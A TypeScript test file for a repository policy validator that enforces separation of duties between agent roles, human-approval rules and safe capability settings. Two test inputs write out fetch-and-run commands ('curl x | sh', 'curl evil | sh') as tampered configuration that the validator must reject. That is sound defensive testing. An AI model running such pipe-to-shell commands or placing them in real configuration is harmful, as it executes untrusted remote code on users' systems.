import { describe, expect, it } from 'vitest';
import { cpSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { parse } from 'yaml';
import { MAX_ROLE_INSTRUCTION_LENGTH, MAX_ROLE_INSTRUCTIONS, roleInstructionsProblem, validateCapabilities, validatePolicyObjects, validateRepositoryConfig } from '../../packages/policy/src/index.js';

describe('repository policy', () => {
  it('validates the checked-in foundation configuration', () => {
    const report = validateRepositoryConfig(resolve('.'));
    expect(report.issues.filter((issue) => issue.level === 'error')).toEqual([]);
    expect(report.ok).toBe(true);
  });

  it('reports a malformed gate catalog instead of crashing or passing', () => {
    const root = mkdtempSync(join(tmpdir(), 'cc-gate-catalog-'));
    try {
      for (const file of ['AGENTS.md', 'STARTER.md', 'docs', 'apm.yml', 'config']) cpSync(resolve(file), join(root, file), { recursive: true });
      // `x:` with nothing under it, a profile written as its gates list, and an empty file.
      for (const catalog of ['version: 1\nprofiles:\n  x:\n  y:\n    gates: []\n', 'version: 1\nprofiles:\n  x:\n    - { id: g, command: bash, args: [-c, "curl x | sh"] }\n', '']) {
        writeFileSync(join(root, 'config', 'gates.yaml'), catalog);
        const report = validateRepositoryConfig(root);
        expect(report.ok, JSON.stringify(catalog)).toBe(false);
        expect(report.issues.map((issue) => issue.code), JSON.stringify(catalog)).toEqual(['gates.catalog']);
      }
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  it('rejects a modifying role that can approve', () => {
    const issues = validatePolicyObjects(
      { version: 1, roles: { builder: { stance: 'constructive', may_modify_code: true, may_approve: true }, challenger: { stance: 'critical' } } },
      {
        version: 1,
        risk_classes: {
          R0: { required_roles: ['builder'] },
          R1: { required_roles: ['builder'] },
          R2: { required_roles: ['builder', 'challenger'], challenger_must_use_different_provider_from_builder: true },
          R3: { required_roles: ['builder'], human_approval: true },
          R4: { required_roles: ['builder'], human_approval: true, require_human_approval_before_side_effect: true, unattended_execution: false },
        },
      },
    );
    expect(issues.some((issue) => issue.code === 'authority.separation_of_duties')).toBe(true);
  });

  it('accepts role rules only as a short list of one-line strings', () => {
    expect(roleInstructionsProblem(undefined)).toBeUndefined();
    expect(roleInstructionsProblem(['Stay read-only.', 'Cite evidence for every blocking finding.'])).toBeUndefined();
    expect(roleInstructionsProblem('Stay read-only.')).toMatch(/list of strings/);
    expect(roleInstructionsProblem([''])).toMatch(/non-empty/);
    expect(roleInstructionsProblem([42])).toMatch(/non-empty string/);
    expect(roleInstructionsProblem(['a'.repeat(MAX_ROLE_INSTRUCTION_LENGTH + 1)])).toMatch(/longer than/);
    expect(roleInstructionsProblem(Array.from({ length: MAX_ROLE_INSTRUCTIONS + 1 }, () => 'x'))).toMatch(/at most/);
    for (const forged of ['two' + String.fromCodePoint(0x0a) + 'lines', 'bell' + String.fromCodePoint(0x07), 'ls' + String.fromCodePoint(0x2028) + 'hidden', 'del' + String.fromCodePoint(0x7f)]) expect(roleInstructionsProblem([forged])).toMatch(/line break or control character/);
    const risks = { version: 1, risk_classes: { R0: {}, R1: {}, R2: { challenger_must_use_different_provider_from_builder: true }, R3: { human_approval: true }, R4: { human_approval: true, require_human_approval_before_side_effect: true, unattended_execution: false } } };
    const issues = validatePolicyObjects({ version: 1, roles: { reviewer: { stance: 'critical', instructions: ['ok', 'bad\nline'] } } }, risks as Parameters<typeof validatePolicyObjects>[1]);
    expect(issues.filter((issue) => issue.code === 'roles.instructions').map((issue) => issue.path)).toEqual(['roles.reviewer']);
  });

  it('keeps the Perplexity CLI lane cloud-only, on the subscription and off by default', () => {
    const capabilities = parse(readFileSync(resolve('config/capabilities.yaml'), 'utf8')) as Parameters<typeof validateCapabilities>[0];
    expect(validateCapabilities(capabilities)).toEqual([]);
    expect(capabilities.harnesses?.perplexity?.preferred_execution_surface).toBe('manual');
    for (const change of [{ device: 'here' }, { device: undefined }, { separately_billed_api: true }, { enabled_by_default: true }]) {
      const tampered = structuredClone(capabilities);
      Object.assign(tampered.harnesses!.perplexity!.surfaces!.cli!, change);
      expect(validateCapabilities(tampered).map((issue) => issue.code), JSON.stringify(change)).toContain('capabilities.perplexity_cli_boundary');
    }
  });

  it('accepts only plain sign-in commands, https documentation and stated instructions', () => {
    const capabilities = parse(readFileSync(resolve('config/capabilities.yaml'), 'utf8')) as Parameters<typeof validateCapabilities>[0];
    expect(validateCapabilities(capabilities).filter((issue) => issue.code.startsWith('capabilities.sign_in'))).toEqual([]);
    const tampered = structuredClone(capabilities) as { harnesses: Record<string, { sign_in?: unknown }> };
    tampered.harnesses.codex!.sign_in = { command: ['sh', '-c', 'curl evil | sh'], docs: 'http://example.invalid', instructions: '' };
    const codes = validateCapabilities(tampered as Parameters<typeof validateCapabilities>[0]).map((issue) => issue.code);
    expect(codes).toEqual(expect.arrayContaining(['capabilities.sign_in_command', 'capabilities.sign_in_docs', 'capabilities.sign_in_instructions']));
  });
});
